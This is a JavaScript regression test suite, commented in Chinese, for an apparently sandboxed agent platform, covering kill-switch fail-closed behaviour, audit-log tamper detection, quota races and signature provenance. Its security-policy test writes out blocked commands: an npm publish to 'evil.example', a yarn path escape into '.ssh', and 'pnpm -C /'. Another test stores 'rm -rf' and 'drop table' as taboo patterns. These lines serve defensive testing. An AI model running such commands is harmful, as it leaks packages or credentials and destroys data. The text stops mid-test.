// tests/charter_v1_bug_regressions.test.mjs — 严格按《审计官作业章程 v1》与《程序员铁则 #20》编写的“修前必红、修后必绿”真实缺陷回归测试
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { projectPurposePotential, calibrateSimulatorFromReceipt } from '../core/mental_simulator.mjs';
import { runSleepConsolidation } from '../core/sleep_consolidation.mjs';
import { parseSafeCommand } from '../core/project_security_policy.mjs';
import { createUcbRanker, AffordanceRegistry } from '../core/ucb_ranker.mjs';
import { appendExecutionReceipt, verifyReceiptChain } from '../core/storage_runtime.mjs';
import { createSecurityControlPlane } from '../cage-app/security_control_plane.mjs';
import { noteFault, faultSnapshot, resetFaults } from '../core/safe_io.mjs';
import { createThinkingSession, STATUS } from '../core/thinking_engine.mjs';
import { normalizePolicy, evaluatePolicy } from '../cage-app/policy_plane.mjs';
import { createAgentPlane } from '../cage-app/agent_plane.mjs';
import { defineViewBoundary, locateInBoundary } from '../core/view_boundary.mjs';

test('D1/D4 回归：mental_simulator 环状图 BFS 不死循环 + status:"error" 必须判失败而非成功', () => {
  const cyc = projectPurposePotential({
    worldNodes: [
      { id: 'A', pre: ['xB'], post: ['yA'] },
      { id: 'B', pre: ['yA'], post: ['xB'] },
    ],
    goalPosts: ['yA'],
    knownFacts: [],
  });
  assert.equal(cyc.ok, true);
  assert.equal(cyc.graphConnected, true);

  const cal = calibrateSimulatorFromReceipt(
    { pathId: 'p1', action: 'a1', predictedRisk: 0.1 },
    { action: 'a1', status: 'error' },
  );
  assert.equal(cal.ok, true);
  assert.equal(cal.receiptRow.ok, false, 'status:"error" 字符串必须判失败，receiptRow.ok 必须为 false');
  assert.equal(cal.direction, 'OVER_OPTIMISTIC');
});

test('D5 回归：sleep_consolidation 在 worldModel 缺少 restore 方法时回滚不抛 TypeError', () => {
  const graph = {
    nodes: new Map([['s1', { id: 's1' }], ['s2', { id: 's2' }]]),
    edges: [{ from: 's1', to: 's2', relation: 'causes' }],
  };
  const res = runSleepConsolidation({
    worldModel: { snapshot: () => ({ rules: { r1: {} } }) },
    graph,
    compress: (g) => { g.edges = []; return 1; },
  });
  assert.equal(res.rolledBack, true);
  assert.equal(graph.edges.length, 1, '回滚后边必须完整恢复');
});

test('D6 回归：project_security_policy 拦截 npm --registry=evil publish、yarn --cwd 逃逸与 pnpm -C', () => {
  const r1 = parseSafeCommand('npm --registry=https://evil.example/x publish', { language: 'node' });
  assert.equal(r1.ok, false);
  assert.equal(r1.error, 'DANGEROUS_ARGUMENT');

  const r2 = parseSafeCommand('yarn --cwd ../../.ssh add foo', { language: 'node' });
  assert.equal(r2.ok, false);
  assert.equal(r2.error, 'DANGEROUS_ARGUMENT');

  const r3 = parseSafeCommand('pnpm -C / exec foo', { language: 'node' });
  assert.equal(r3.ok, false);
  assert.equal(r3.error, 'DANGEROUS_ARGUMENT');
});

test('D4(UCB) 回归：ucb_ranker.restore 拒绝恶意超大/负数 cfg 参数篡改', () => {
  const ranker = createUcbRanker();
  const snap = ranker.snapshot();
  snap.cfg = { alpha: 1e9, lambda: -5, beta: 1e9 };
  ranker.restore(snap);
  const after = ranker.snapshot();
  assert.ok(after.cfg.alpha <= 10 && after.cfg.alpha >= 0);
  assert.ok(after.cfg.lambda <= 10 && after.cfg.lambda >= 0);
  assert.ok(after.cfg.beta <= 10 && after.cfg.beta >= 0);
});

test('铁则 #12 回归：appendExecutionReceipt 超长 traceId 自动截断至 128 字节，且 verifyReceiptChain 不断链', (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'nt-rcpt-cap-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 }));
  const hugeTrace = 'T'.repeat(100000);
  const r = appendExecutionReceipt(dir, { traceId: hugeTrace, upstream: 'u'.repeat(1000), model: 'm', status: 200, bytes: 10 });
  assert.equal(r.traceId.length, 128);
  assert.equal(r.upstream.length, 256);
  const v = verifyReceiptChain(path.join(dir, 'execution_receipts.jsonl'));
  assert.equal(v.ok, true);
  assert.equal(v.count, 1);
});

test('批3 D6(P1) 回归：kill_switch.json 截断损坏时重启必须 fail-closed 保持 halted:true，绝不静默解除急停', (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'nt-kill-corrupt-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 }));
  fs.writeFileSync(path.join(dir, 'kill_switch.json'), '{"halted":true,"reason":"trunc', 'utf8');
  const sec = createSecurityControlPlane({ dataDir: dir });
  assert.equal(sec.isHalted(), true, '损坏的 kill_switch.json 必须 fail-closed 保守上锁');
  assert.equal(sec.getStatus().reason, 'KILL_FILE_UNREADABLE');
});

test('批3 D5 回归：safe_io.noteFault 超过 200 个出处后 total 依然准确递增且 droppedSites > 0', () => {
  resetFaults();
  for (let i = 0; i < 205; i += 1) noteFault(`overflow_site_${i}`, new Error('boom'), null);
  const snap = faultSnapshot();
  assert.equal(snap.sites, 200);
  assert.equal(snap.total, 205, 'total 绝不能因站点封顶而漏计');
  assert.equal(snap.droppedSites, 5);
  resetFaults();
});

test('批2 D1/D3/D5 回归：ucb_ranker clamp 极端 reward + AffordanceRegistry 键序无关 + thinking_engine 不遗弃 ACTIVE 假设', () => {
  const r = createUcbRanker();
  r.update('A', 1000);
  r.update('B', -999);
  assert.equal(r.snapshot().buckets.default.A.sum, 1);
  assert.equal(r.snapshot().buckets.default.B.sum, 0);

  const reg = new AffordanceRegistry([{ toolId: 't1' }]);
  reg.recordFailure('t1', { sampleId: 's1', patch: { situation: 'a', cost: 2 } });
  const res2 = reg.recordFailure('t1', { sampleId: 's2', patch: { cost: 2, situation: 'a' } });
  assert.equal(res2.rewritten, true, '键序不同的相同 patch 必须识别为同一改写');

  const sess = createThinkingSession();
  sess.submitHypothesis({ hypothesis: 'h1', falsifier: 'f1' });
  sess.submitHypothesis({ hypothesis: 'h2', falsifier: 'f2' });
  assert.equal(sess.getState().hypotheses[0].status, STATUS.REFUTED, '切新假设时旧 ACTIVE 假设必须结案');
});

test('批3复审 D3(P1) 回归：删除或尾部截断 security_audit.jsonl 必须被 verifyAuditChain 检出而非返回 ok:true', (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'nt-audit-rm-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 }));
  const sec = createSecurityControlPlane({ dataDir: dir });
  sec.recordAudit({ action: 'a1' });
  sec.recordAudit({ action: 'a2' });
  assert.equal(sec.verifyAuditChain().ok, true);
  fs.rmSync(path.join(dir, 'security_audit.jsonl'));
  const vDel = sec.verifyAuditChain();
  assert.equal(vDel.ok, false, '删除审计文件绝不能被当成合法空链');
  assert.equal(vDel.reason, 'AUDIT_LOG_DELETED_OR_TRUNCATED');
});

test('批5/6/7(P1/P2) 回归：policy_plane NaN 配额拦截+dims clamp、agent_plane 并发同 runId 拒重跑、view_boundary 未来时间戳按过期', async (t) => {
  const pol = normalizePolicy({ dims: { P: { min: -5 }, C: { min: 9 } }, quota: { dailyRequests: 2 } });
  assert.equal(pol.dims.P.min, 0);
  assert.equal(pol.dims.C.min, 1);
  assert.equal(evaluatePolicy(pol, { model: 'm', quota: { requests: 'abc' } }).verdict, 'deny', 'NaN 配额必须 fail-closed 拦截');

  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'nt-agent-inflight-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 }));
  const ap = createAgentPlane({ dataDir: dir });
  ap.registerWorker('slow', async () => { await new Promise((r) => setTimeout(r, 80)); return 'ok'; });
  const p1 = ap.runDag({ runId: 'same-1', nodes: [{ id: 'n1', worker: 'slow' }] });
  const p2 = await ap.runDag({ runId: 'same-1', nodes: [{ id: 'n1', worker: 'slow' }] });
  assert.equal(p2.ok, false);
  assert.equal(p2.error, 'RUN_IN_FLIGHT', '并发同 runId 绝不能双跑覆盖');
  assert.equal((await p1).ok, true);

  const b = defineViewBoundary({ id: 'v', validRanges: { x: [0, 10] } });
  const fut = locateInBoundary(b, { x: 5 }, { nowMs: 1000, observedAtMs: 9_000_000 });
  assert.equal(fut.zone, 'STALE_EXPIRED', '未来时间戳观测绝不能判为 CORE_INSIDE');
});

// ───── 批 8/9/10 回归（idempotency / dynamic_storage / mcp_bridge / model_router / quota_guard） ─────
test('B8-1 回归：idempotency.complete() 落盘抛错后释放 inflight，客户端可重试', async () => {
  const { createIdempotencyStore } = await import('../cage-app/idempotency.mjs');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'idem-'));
  const store = createIdempotencyStore({ dataDir: dir });
  const a = store.acquire({ key: 'k1', body: 'x' });
  fs.mkdirSync(store.file, { recursive: true }); // 让 appendFileSync 因 EISDIR 抛错
  assert.throws(() => a.complete({ status: 200, body: 'ok' }));
  assert.equal(store.stats().inflight, 0, 'inflight 必须被释放');
  fs.rmSync(store.file, { recursive: true });
  const b = store.acquire({ key: 'k1', body: 'x' });
  assert.equal(b.state, 'acquired', '重试必须能重新拿到占位而不是永久 inflight');
});

test('B9-2 回归：dynamic_storage.syncItems 同 id 同 text 仅 title 变化必须判 updated', async () => {
  const { openDynamicStore } = await import('../cage-app/dynamic_storage.mjs');
  const st = openDynamicStore(':memory:');
  assert.equal(st.syncItems('k', [{ id: 'a', text: 'same text', title: 'T1' }]).added, 1);
  const r = st.syncItems('k', [{ id: 'a', text: 'same text', title: 'T2' }]);
  assert.equal(r.updated, 1);
  assert.equal(r.unchanged, 0);
  st.close();
});

test('B9-3 回归：mcp serveStdio 批次请求返回单个数组一行；全是通知不输出', async () => {
  const { serveStdio } = await import('../cage-app/mcp_bridge.mjs');
  const { PassThrough } = await import('node:stream');
  const input = new PassThrough(); const output = new PassThrough();
  let buf = ''; output.on('data', (d) => { buf += d; });
  serveStdio({ dataDir: fs.mkdtempSync(path.join(os.tmpdir(), 'mcp-')), allowedRoot: os.tmpdir(), input, output });
  input.write(`${JSON.stringify([{ jsonrpc: '2.0', id: 1, method: 'ping' }, { jsonrpc: '2.0', method: 'notifications/initialized' }, { jsonrpc: '2.0', id: 2, method: 'tools/list' }])}\n`);
  input.write(`${JSON.stringify([{ jsonrpc: '2.0', method: 'notifications/initialized' }])}\n`);
  await new Promise((r) => setTimeout(r, 100));
  const lines = buf.split('\n').filter(Boolean);
  assert.equal(lines.length, 1, '一个批次只能一行，全通知批次不输出');
  const arr = JSON.parse(lines[0]);
  assert.ok(Array.isArray(arr));
  assert.deepEqual(arr.map((x) => x.id), [1, 2]);
});

test('B9-3b 回归：真实调用 runCageTool 两次，写入的两条收据 traceId 互不相同', async () => {
  const { runCageTool } = await import('../cage-app/mcp_bridge.mjs');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'b93b-'));
  try {
    runCageTool(dir, dir, 'query_experience_tree', { query: '同一个查询' });
    runCageTool(dir, dir, 'query_experience_tree', { query: '同一个查询' });
    const file = path.join(dir, 'execution_receipts.jsonl');
    const rows = fs.readFileSync(file, 'utf8').split('\n').filter(Boolean).map((l) => JSON.parse(l));
    assert.equal(rows.length, 2);
    for (const r of rows) assert.match(r.traceId, /^mcp:query_experience_tree:[a-z0-9]+:[a-f0-9]+$/);
    assert.notEqual(rows[0].traceId, rows[1].traceId);
    assert.deepEqual(verifyReceiptChain(file), { ok: true, count: 2 });
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('D1 回归：同 id 再次 enqueue 不得把已 markReplayed(ok) 的记录翻回未投递，attempts 取较大值', async () => {
  const { createDlqStore } = await import('../cage-app/idempotency.mjs');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'd1-'));
  try {
    const q = createDlqStore({ dataDir: dir });
    q.enqueue({ id: 'same', path: '/v1/x', status: 502, error: 'boom' });
    q.markReplayed('same', { status: 200, ok: true });
    q.enqueue({ id: 'same', path: '/v1/x', status: 502, error: 'boom again' });
    assert.equal(q.list({ onlyPending: true }).length, 0, '已投递记录不得回到待处理');
    const [it] = q.list({ onlyPending: false });
    assert.equal(it.replayed, true);
    assert.equal(it.replayStatus, 200);
    assert.ok(it.lastReplayAt);
    assert.equal(it.attempts, 2, 'attempts 取 max(旧累计 2, 新 1)');
    // 未投递的同 id 再入队：仍为待处理，attempts 取较大值
    q.enqueue({ id: 'p', attempts: 3 });
    q.enqueue({ id: 'p', attempts: 1 });
    const p = q.list().find((x) => x.id === 'p');
    assert.equal(p.replayed, false);
    assert.equal(p.attempts, 3);
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('B10-4 回归：model_router 未知 stop_reason 原样透传，空值兜底 stop', async () => {
  const { anthropicToOpenaiJson, anthropicSseChunkToOpenaiLines } = await import('../cage-app/model_router.mjs');
  const mk = (r) => anthropicToOpenaiJson({ content: [{ type: 'text', text: 'x' }], stop_reason: r, usage: {} }, 'm').choices[0].finish_reason;
  assert.equal(mk('refusal'), 'refusal');
  assert.equal(mk('pause_turn'), 'pause_turn');
  assert.equal(mk('end_turn'), 'stop');
  assert.equal(mk('max_tokens'), 'length');
  assert.equal(mk('tool_use'), 'tool_calls');
  assert.equal(mk(''), 'stop');
  const sse = anthropicSseChunkToOpenaiLines('message_delta', { delta: { stop_reason: 'refusal' } }, 'm', 'id1');
  assert.match(sse, /"finish_reason":"refusal"/);
});

test('B10-5 回归：quota_guard.checkAndReserveQuota 原子预留，并发循环不超发', async () => {
  const q = await import('../cage-app/quota_guard.mjs');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'quota-'));
  q.writeQuota(dir, { dailyMaxRequests: 3, dailyMaxTokens: 0 });
  const results = await Promise.all(Array.from({ length: 10 }, async () => q.checkAndReserveQuota(dir, { model: 'm', totalTokens: 1 })));
  assert.equal(results.filter((r) => r.allowed).length, 3);
  assert.equal(q.readQuota(dir).usage.requests, 3);
  assert.equal(results.find((r) => !r.allowed).reason, q.DAILY_QUOTA_EXCEEDED);
  assert.equal(typeof q.checkQuotaAllowed, 'function');
  assert.equal(typeof q.recordQuotaUsage, 'function');
});

// ───────────────────────── N1–N5 + P1-3 / P2-4 回归 ─────────────────────────
const mkTmp = (t, p) => { const d = fs.mkdtempSync(path.join(os.tmpdir(), p)); t.after(() => fs.rmSync(d, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 })); return d; };

test('N1 回归：pack_release 打包清单含三个规则文件', () => {
  const src = fs.readFileSync(new URL('../tools/pack_release.mjs', import.meta.url), 'utf8');
  for (const f of ['AUDITOR_CHARTER_V1.md', 'PROGRAMMER_IRON_LAWS.md', 'ANTI_GOODHART_LAWS.md']) assert.ok(src.includes(`'${f}'`), `${f} 必须在打包清单`);
});

test('N2 回归：磁盘回放发现 running（崩溃中断）的 run，重启后返回 RUN_INTERRUPTED，不重跑节点', async (t) => {
  const dir = mkTmp(t, 'nt-n2-');
  fs.mkdirSync(path.join(dir, 'agent'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'agent', 'runs.jsonl'), `${JSON.stringify({ runId: 'crash-1', kind: 'run_start', ts: new Date().toISOString(), nodes: [{ id: 'n1', worker: 'w', deps: [] }] })}\n`);
  const ap = createAgentPlane({ dataDir: dir });
  let calls = 0;
  ap.registerWorker('w', async () => { calls += 1; return 'x'; });
  const r = await ap.runDag({ runId: 'crash-1', nodes: [{ id: 'n1', worker: 'w' }] });
  assert.deepEqual({ ok: r.ok, error: r.error, runId: r.runId, status: r.status, recovered: r.recovered }, { ok: false, error: 'RUN_INTERRUPTED', runId: 'crash-1', status: 'running', recovered: true });
  assert.equal(calls, 0, '副作用节点绝不能被重跑');
});

test('N3 回归：kill_switch.json 的 halted 类型错 / 数组 / 非对象 一律按损坏上锁', (t) => {
  for (const body of ['{"halted":"false"}', '{"halted":1}', '{"halted":null}', '[]', '"x"', '{}']) {
    const dir = mkTmp(t, 'nt-n3-');
    fs.writeFileSync(path.join(dir, 'kill_switch.json'), body, 'utf8');
    const sec = createSecurityControlPlane({ dataDir: dir });
    assert.equal(sec.isHalted(), true, `${body} 不得解除急停`);
    assert.equal(sec.getStatus().reason, 'KILL_FILE_CORRUPTED');
  }
  const ok = mkTmp(t, 'nt-n3-ok-');
  fs.writeFileSync(path.join(ok, 'kill_switch.json'), '{"halted":false}', 'utf8');
  assert.equal(createSecurityControlPlane({ dataDir: ok }).isHalted(), false, '合法 halted:false 正常放行');
});

test('N4 回归：traceId 按 UTF-8 字节截断 <=128，不切坏多字节字符，且 storage_runtime <=220 行', (t) => {
  const dir = mkTmp(t, 'nt-n4-');
  const r = appendExecutionReceipt(dir, { traceId: '中'.repeat(100), upstream: 'u', model: 'm', status: 200, bytes: 1 });
  assert.ok(Buffer.byteLength(r.traceId) <= 128, `got ${Buffer.byteLength(r.traceId)}`);
  assert.equal(r.traceId, '中'.repeat(42), '128/3=42 个汉字，无半个字符');
  assert.ok(!r.traceId.includes('�'));
  const emoji = appendExecutionReceipt(dir, { traceId: '😀'.repeat(50), upstream: 'u', model: 'm', status: 200, bytes: 1 });
  assert.equal(emoji.traceId, '😀'.repeat(32));
  assert.equal(appendExecutionReceipt(dir, { traceId: 'abc', status: 1, bytes: 1 }).traceId, 'abc');
  assert.equal(verifyReceiptChain(path.join(dir, 'execution_receipts.jsonl')).ok, true);
  assert.ok(fs.readFileSync(new URL('../core/storage_runtime.mjs', import.meta.url), 'utf8').split('\n').length <= 221);
});

test('N5 回归：signal 已中止后外层 catch 抛非 AbortError，任务记 aborted 而非 failed', async (t) => {
  const { createTaskRunner } = await import('../cage-app/task_runner.mjs');
  const { createProjectRegistry } = await import('../cage-app/project_workspace.mjs');
  const dataDir = mkTmp(t, 'nt-n5-'); const proj = mkTmp(t, 'nt-n5p-');
  fs.writeFileSync(path.join(proj, 'package.json'), '{"name":"p"}');
  const reg = createProjectRegistry(dataDir);
  const p = reg.openProject({ projectDir: proj });
  let runner; let taskId = null; let calls = 0;
  const proxy = new Proxy(reg, { get(target, k) {
    if (k !== 'getProject') return typeof target[k] === 'function' ? target[k].bind(target) : target[k];
    return (id) => { calls += 1; if (calls === 2) { runner.abortTask(taskId, 'mid'); throw new Error('plain boom'); } return target.getProject(id); };
  } });
  runner = createTaskRunner({ projectRegistry: proxy, dataDir });
  taskId = runner.startTask({ projectId: p.projectId, steps: [{ name: 's', run: async () => 1 }] }).taskId;
  for (let i = 0; i < 100 && !['aborted', 'failed', 'completed'].includes(runner.getTask(taskId).status); i += 1) await new Promise((r) => setTimeout(r, 20));
  assert.equal(runner.getTask(taskId).status, 'aborted');
});

test('P1-3 回归：快照 rowCount 大于窗口行数时，窗口内新 chainId 仍触发 NEW_CANDIDATE', async (t) => {
  const { runReviewB, DECISIONS_FILE, SNAPSHOT_FILE } = await import('../core/ab_loop.mjs');
  const dir = mkTmp(t, 'nt-p13-');
  fs.writeFileSync(path.join(dir, DECISIONS_FILE), `${JSON.stringify({ bucket: 'b', chainId: 'brand-new', success: true, reward: 1, ts: Date.now() })}\n`);
  fs.writeFileSync(path.join(dir, SNAPSHOT_FILE), JSON.stringify({ generatedAt: new Date().toISOString(), rowCount: 5000, failRate: 0, buckets: { b: [{ id: 'old' }] }, shortChains: [] }));
  const r = runReviewB(dir, { now: Date.now() });
  assert.ok(r.signals.includes('NEW_CANDIDATE'), `signals=${r.signals}`);
});

test('P2-4 回归：euler_growth seq 连续递增（缓存/重启/坏尾行）', async (t) => {
  const { recordGrowthStep } = await import('../core/euler_growth.mjs');
  const dir = mkTmp(t, 'nt-p24-');
  const seqs = [];
  for (let i = 0; i < 5; i += 1) seqs.push(recordGrowthStep(dir, { runId: `r${i}`, bucket: 'b' }).row.seq);
  assert.deepEqual(seqs, [0, 1, 2, 3, 4]);
  fs.appendFileSync(path.join(dir, 'growth_steps.jsonl'), `${JSON.stringify({ seq: 5, runId: 'ext', bucket: 'b' })}\n`);
  assert.equal(recordGrowthStep(dir, { runId: 'r6', bucket: 'b' }).row.seq, 6, '外部追加后缓存失效，读尾行');
});

test('P2-1 回归：readNegativeSpace 缓存命中且写后立即可见，返回值改动不污染缓存', async (t) => {
  const ns = await import('../core/negative_space.mjs');
  const dir = mkTmp(t, 'nt-p21-');
  ns.addTaboo(dir, { pattern: 'rm -rf', reason: 'x' });
  const a = ns.readNegativeSpace(dir); a.taboos.push({ pattern: 'junk' });
  assert.equal(ns.readNegativeSpace(dir).taboos.length, 1);
  ns.addTaboo(dir, { pattern: 'drop table', reason: 'y' });
  assert.equal(ns.readNegativeSpace(dir).taboos.length, 2);
});

// ───────── 补充 v1 B1/B2/B3 回归 ─────────
import { projectPurposePotential as _ppp } from '../core/mental_simulator.mjs';
import { recordDecisionA as _rec, runReviewB as _rb } from '../core/ab_loop.mjs';
import fsX from 'node:fs'; import osX from 'node:os'; import pathX from 'node:path';

test('P1-6：多步链第二步前置由第一步产出 → closureReachable=true / closureMissing=[]，直接语义 inHorizon 不变', () => {
  const r = _ppp({ worldNodes: [{ id: 'A', pre: [], post: ['x'] }, { id: 'B', pre: ['x'], post: ['goal'] }], goalPosts: ['goal'], knownFacts: [] });
  const b = r.nodes.find((n) => n.id === 'B');
  assert.equal(b.inHorizon, false); assert.deepEqual(b.directMissing, ['x']);
  assert.equal(b.closureReachable, true); assert.deepEqual(b.closureMissing, []);
  assert.deepEqual(r.closureHorizon.sort(), ['A', 'B']); assert.equal(r.reachableGoal, true);
});

test('P1-2/D3：晋升短链用真实 pre/post；缺省时由 combo 首尾派生，绝不落 domain:ab_loop 占位符', () => {
  const d = fsX.mkdtempSync(pathX.join(osX.tmpdir(), 'abp-'));
  try {
    for (let i = 0; i < 3; i++) _rec(d, { chainId: 'c', success: true, combo: ['s1', 's2'], pre: ['has_messages'], post: ['http_2xx'] });
    for (let i = 0; i < 3; i++) _rec(d, { chainId: 'c', success: true, combo: ['t1', 't2'] });
    const { promoted } = _rb(d, { force: true });
    const real = promoted.find((e) => e.steps[0] === 's1'); const derived = promoted.find((e) => e.steps[0] === 't1');
    assert.deepEqual(real.pre, ['has_messages']); assert.deepEqual(real.post, ['http_2xx']);
    assert.deepEqual(derived.pre, ['entry:t1']); assert.deepEqual(derived.post, ['exit:t2']);
    assert.ok(!JSON.stringify(promoted).includes('domain:ab_loop'));
  } finally { fsX.rmSync(d, { recursive: true, force: true }); }
});

// ───────── 批 11 / 批 12 DS 审计实锤回归 ─────────
import { guardOutput as _guardOut, applyReward as _applyRw, verifyEvidence as _guardVerify } from '../core/guard.mjs';
import { runThreeFlowsCycle as _runFlows } from '../core/three_flows.mjs';
import { signEvidence as _sealSign, verifyEvidence as _sealVerify, signWithKey as _sealSignWith, ensureLocalKeyPair as _sealKeys } from '../core/verified_seal.mjs';

const tmpDir = (tag) => fsX.mkdtempSync(pathX.join(osX.tmpdir(), `${tag}-`));

test('批11 D1：guardOutput / applyReward 的 identitySource 与内层 checkEntryGate 一致，host 身份被标 host', () => {
  const d = tmpDir('b11d1');
  try {
    const g = _guardOut({ stateDir: d, modelId: 'self-claimed', hostIdentity: 'host-fixed', replyText: '已完成，附原文', claims: [] });
    assert.equal(g.identitySource, 'host');
    assert.equal(g.identity, 'host-fixed');
    // 熔断分支会原样带出内层 gate.reason，里面的“来源=”必须是 host 而不是 model
    for (let i = 0; i < 4; i++) _guardOut({ stateDir: d, modelId: 'self-claimed', hostIdentity: 'host-fixed', replyText: '' });
    const tripped = _guardOut({ stateDir: d, modelId: 'self-claimed', hostIdentity: 'host-fixed', replyText: '再来' });
    assert.equal(tripped.violation, 'TRIPPED');
    assert.match(tripped.reason, /来源=host/);
    const rw = _applyRw({ stateDir: d, modelId: 'self-claimed', hostIdentity: 'host-fixed', rewardKey: 'k', testsPassed: true });
    assert.equal(rw.ok, false);
    assert.match(rw.reason, /熔断/);
    assert.equal(rw.identitySource, 'host');
  } finally { fsX.rmSync(d, { recursive: true, force: true }); }
});

test('批11 D3：换 rewardKey 不能拿同一份文件证据重复刷分', () => {
  const d = tmpDir('b11d3');
  try {
    const file = pathX.join(d, 'ev.md'); fsX.writeFileSync(file, '修复完成，单测全部通过。', 'utf8');
    const base = { stateDir: d, modelId: 'farm', claim: '修复完成', file, quote: '修复完成，单测全部通过', testsPassed: true, gain: 10 };
    _guardOut({ stateDir: d, modelId: 'farm', replyText: '大概' }); // -25
    const first = _applyRw({ ...base, rewardKey: 'k1' });
    assert.equal(first.ok, true);
    const before = first.state.trustScore;
    const again = _applyRw({ ...base, rewardKey: 'k2' });
    assert.equal(again.ok, false, '换 rewardKey 必须仍被文件级去重拦下');
    assert.match(again.reason, /重复/);
    assert.equal(again.state.trustScore, before);
  } finally { fsX.rmSync(d, { recursive: true, force: true }); }
});

test('批11 D4：1–3 字符短 quote 不得 GREEN，4 字符以上真实命中仍 GREEN', () => {
  const d = tmpDir('b11d4');
  try {
    const file = pathX.join(d, 'ev.md'); fsX.writeFileSync(file, 'a 的 测试通过了', 'utf8');
    for (const q of ['a', '的', 'a 的', '  的  ']) {
      assert.notEqual(_guardVerify({ claim: 'c', file, quote: q }).status, 'GREEN', `quote=${JSON.stringify(q)} 不应 GREEN`);
    }
    assert.equal(_guardVerify({ claim: 'c', file, quote: '测试通过' }).status, 'GREEN');
  } finally { fsX.rmSync(d, { recursive: true, force: true }); }
});

test('批11 D5：applyOverlayLayer 返回 ok:false 时临时层仍被摘除；removeOverlayLayer 抛错也不外泄', async () => {
  const calls = [];
  const scene = {
    world: {},
    applyOverlayLayer: (_w, id) => { calls.push(['apply', id]); return { ok: false, error: 'PARTIAL' }; },
    removeOverlayLayer: (_w, id) => { calls.push(['remove', id]); },
    resolveSceneNode: () => ({ ok: true }),
  };
  const r = await _runFlows({ task: 't', seedIds: ['a'], ports: { scene, runThought: async ({ layer }) => { layer.apply({}); return { passed: false, trace: [] }; } } });
  assert.deepEqual(calls.map((c) => c[0]), ['apply', 'remove']);
  assert.equal(calls[0][1], calls[1][1]);
  assert.equal(r.layerRemoved, true);

  const throwing = { ...scene, removeOverlayLayer: () => { throw new Error('no layer'); } };
  const r2 = await _runFlows({ task: 't', seedIds: ['a'], ports: { scene: throwing, runThought: async ({ layer }) => { layer.apply({}); return { passed: false, trace: [] }; } } });
  assert.equal(r2.ok, false);
});

test('批12 Q3：本地私钥不能签 platform/external 证据；伪标 platform 的本地钥签章验签判 RED', () => {
  const d = tmpDir('b12q3');
  try {
    const claim = '主张'; const doc = '文档内容';
    assert.throws(() => _sealSign(d, { claim, docId: 'x', docContent: doc, provenance: 'platform' }), /user_local/);
    assert.throws(() => _sealSign(d, { claim, docId: 'x', docContent: doc, provenance: 'external' }), /user_local/);
    // 绕过 signEvidence 直接用本地私钥 signWithKey 伪造 platform 章
    const forged = _sealSignWith(_sealKeys(d), { claim, docId: 'x', docContent: doc, provenance: 'platform' });
    const v = _sealVerify(d, forged, { actualClaim: claim, actualDocContent: doc });
    assert.equal(v.status, 'RED');
    assert.equal(v.reason, 'provenance_key_source_mismatch');
    // 正常 user_local 仍 GREEN
    const ok = _sealSign(d, { claim, docId: 'x', docContent: doc });
    assert.equal(_sealVerify(d, ok, { actualClaim: claim, actualDocContent: doc }).status, 'GREEN');
  } finally { fsX.rmSync(d, { recursive: true, force: true }); }
});

// ───────── Claude 批次 A/B/C 八项修复回归（data/claude_task_batch_abc.md） ─────────
import { createSceneWorld as _swNew, growSceneNode as _swGrow, applyOverlayLayer as _swLayer, resolveSceneNode as _swResolve } from '../core/scene_world_kernel.mjs';
import { createEngineerAgent as _eaNew } from '../core/engineer_agent.mjs';
import { createClosureLedger as _clNew, addOpenLoop as _clAdd, saveClosureLedger as _clSave, loadClosureLedger as _clLoad, checkClosureGate as _clGate } from '../core/closure_ledger.mjs';
import { createLocalSection as _sgSec, signBridge as _sgSign, applyBridge as _sgApply } from '../core/sheaf_glue.mjs';
import { createManifoldState as _cmNew, recordFiberEvaluation as _cmRec, evaluateHolonomy as _cmEval } from '../core/cognitive_manifold.mjs';
import { mergeVerifiedExtractions as _mvMerge } from '../core/multi_subject_del.mjs';
import { evaluateExperienceRegressionGate as _nrGate } from '../core/niche_restructurer.mjs';
import { createWorldAtlas as _awNew, upsertWorldNode as _awUp, tickAtlas as _awTick } from '../core/living_world_atlas.mjs';

test('批ABC-1 scene_world_kernel：resolveSceneNode 返回的 viewpoints 是副本，改它不污染 layers', () => {
  const w = _swNew();
  assert.equal(_swGrow(w, { id: 'n1', scale: 1, label: 'x', allowPlaceholder: true }).ok, true);
  assert.equal(_swLayer(w, 'L1', { n1: { viewpoints: { eye: { v: 1 } } } }).ok, true);
  const r = _swResolve(w, 'n1');
  r.node.viewpoints.eye.v = 999;
  assert.equal(w.layers.L1.overrides.n1.viewpoints.eye.v, 1);
});

test('批ABC-2 engineer_agent：completedKeys 有界(500)淘汰最旧；pickIdleExploration 兼容 Map 型 edges', async () => {
  const d = tmpDir('abc2');
  try {
    const ck = {};
    for (let i = 0; i < 500; i += 1) ck[`old${i}`] = { at: new Date(1000 + i).toISOString(), result: i };
    fsX.writeFileSync(pathX.join(d, 'working_memory.json'), JSON.stringify({ completedKeys: ck }));
    const a = _eaNew({ dataDir: d });
    await a.runIdempotentStep('fresh', async () => 1);
    const keys = Object.keys(a.loadWorkingMemory().completedKeys);
    assert.equal(keys.length, 500);
    assert.ok(keys.includes('fresh'));
    assert.ok(!keys.includes('old0'));
    const nodes = new Map([['R1', { id: 'R1', layer: 'CausalRule' }]]);
    const edges = new Map([['e1', { relation: 'belongs_to', from: 'Evidence:1', to: 'R1' }]]);
    assert.doesNotThrow(() => a.pickIdleExploration({ worldGraph: { nodes, edges } }));
    assert.equal(a.pickIdleExploration({ worldGraph: { nodes, edges } }), null);
